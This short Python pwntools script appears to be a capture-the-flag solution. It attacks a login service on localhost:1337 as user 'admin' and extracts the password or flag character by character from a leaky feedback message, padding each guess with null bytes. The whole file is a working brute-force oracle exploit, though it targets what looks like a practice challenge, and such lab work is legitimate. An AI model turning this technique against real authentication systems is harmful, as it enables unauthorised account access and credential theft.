import string
import pwn
import time
from tqdm import tqdm

proc = pwn.remote('localhost', '1337')


def get_char(idx):
    for c in string.printable:
        time.sleep(0.01)
        proc.recvuntil(b'Please enter your username: ')
        proc.sendline(b'admin')
        proc.recvuntil(b'Please enter your password: ')
        proc.sendline(b'\0' * idx + c.encode())  # https://xkcd.com/2700/
        proc.recvuntil(b'The password is incorrect, but ')
        right = int(proc.recvuntil(b' characters are correct and in the right place, and ', drop=True))
        wrong_place = int(proc.recvuntil(b' characters are in the wrong place.', drop=True))
        if right == 1:
            return c
    raise IndexError(f'No char matched at idx {idx}')


flag = ''
try:
    for _ in tqdm(range(200)):
        flag += get_char(len(flag))
        tqdm.write(flag)
except IndexError as e:
    print(e)
    print(flag)
